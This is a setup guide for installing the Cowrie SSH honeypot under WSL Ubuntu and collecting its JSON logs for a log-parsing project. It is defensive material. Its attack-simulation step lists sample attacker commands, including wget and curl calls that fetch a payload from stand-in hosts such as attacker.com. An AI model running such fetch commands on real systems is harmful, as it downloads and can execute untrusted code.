# Intelligent Honeypot Setup Guide

## Phase 1: Honeypot Installation & Setup

This guide helps you set up Cowrie SSH honeypot on Windows Subsystem for Linux (WSL).

---

## Step 1: Install WSL2 with Ubuntu

### On Windows (PowerShell as Admin):

```powershell
# Enable WSL2
wsl --install -d Ubuntu

# Verify installation
wsl -l -v
```

After installation, launch Ubuntu terminal.

---

## Step 2: Install Cowrie in WSL Ubuntu

### Update system packages:

```bash
sudo apt-get update
sudo apt-get upgrade -y
```

### Install dependencies:

```bash
sudo apt-get install -y \
    git \
    python3 \
    python3-pip \
    python3-venv \
    libssl-dev \
    libffi-dev \
    build-essential
```

### Clone and install Cowrie:

```bash
cd ~
git clone https://github.com/cowrie/cowrie.git
cd cowrie
python3 -m venv cowrie-env
source cowrie-env/bin/activate
pip install --upgrade pip
pip install -r requirements.txt
```

### Configure Cowrie:

```bash
# Copy default config
cp etc/cowrie.conf.dist etc/cowrie.conf

# Edit configuration (optional)
nano etc/cowrie.conf
```

Key settings in cowrie.conf:
- `[honeypot]` section: hostname, timezone
- `[output_jsonlog]` section: ensure JSON logging is enabled
- `[ssh]` section: port (default 2222, change to 22 if running as root)

### Run Cowrie:

```bash
# Start honeypot
./bin/cowrie start

# Check status
./bin/cowrie status

# View logs in real-time
tail -f var/log/cowrie/cowrie.json
```

---

## Step 3: Simulate Attacks (Generate Logs)

From another terminal:

```bash
# SSH into honeypot (from Windows or another WSL terminal)
ssh -p 2222 root@localhost

# Or from outside:
ssh -p 2222 root@<your-wsl-ip>
```

Try common attacker commands:
```
login: root
password: root  (or just press enter)

# Once logged in, execute these:
whoami
ls -la
wget http://example.com/malware.sh
sudo su
curl http://attacker.com/payload
```

These commands will be logged in `var/log/cowrie/cowrie.json`.

---

## Step 4: Access Logs

The logs are stored in JSON format:

**Location on WSL:**
```bash
~/cowrie/var/log/cowrie/cowrie.json
```

**Copy logs to Windows:**
```bash
# From Windows (PowerShell)
wsl cp ~/cowrie/var/log/cowrie/cowrie.json /mnt/c/HoneyPot_Intelligent/data/cowrie.json
```

**Or set up auto-sync:**

Add this to your project's backend to read from WSL logs directly.

---

## Step 5: Verify Log Format

View a sample log entry:

```bash
head -1 ~/cowrie/var/log/cowrie/cowrie.json | python3 -m json.tool
```

Expected fields:
- `timestamp`: ISO format
- `src_ip`: attacker IP
- `session`: unique session ID
- `eventid`: event type (e.g., cowrie.session.connect, cowrie.command.input)
- `command`: executed command
- `status`: success/failure

---

## Sample Log Entry

```json
{
  "eventid": "cowrie.session.connect",
  "timestamp": "2026-04-30T10:15:32.123456Z",
  "src_ip": "192.168.1.100",
  "src_port": 54321,
  "dst_ip": "192.168.1.1",
  "dst_port": 2222,
  "session": "a1b2c3d4",
  "protocol": "ssh2",
  "message": "New connection"
}
```

---

## Troubleshooting

**Cowrie won't start:**
```bash
./bin/cowrie start
# Check logs
cat var/log/cowrie/cowrie.log
```

**Port already in use:**
```bash
# Change port in cowrie.conf to 2223 or higher
sudo lsof -i :2222  # Check what's using the port
```

**Permission denied:**
```bash
# Make sure you're in the cowrie directory
# And sourced the virtual environment
source cowrie-env/bin/activate
```

---

## Next Steps

1. ✅ Cowrie is running and generating logs
2. ⏳ Move logs to the project data folder
3. ⏳ Proceed to Phase 2: Log Parsing

---

## Manual Log Generation (Alternative)

If you don't want to set up Cowrie immediately, you can use sample logs. We've prepared a sample Cowrie log file for testing:

```bash
# Use provided sample data
cp data/sample_cowrie.json data/cowrie.json
```

This allows you to test Phases 2-8 while Cowrie runs in the background.
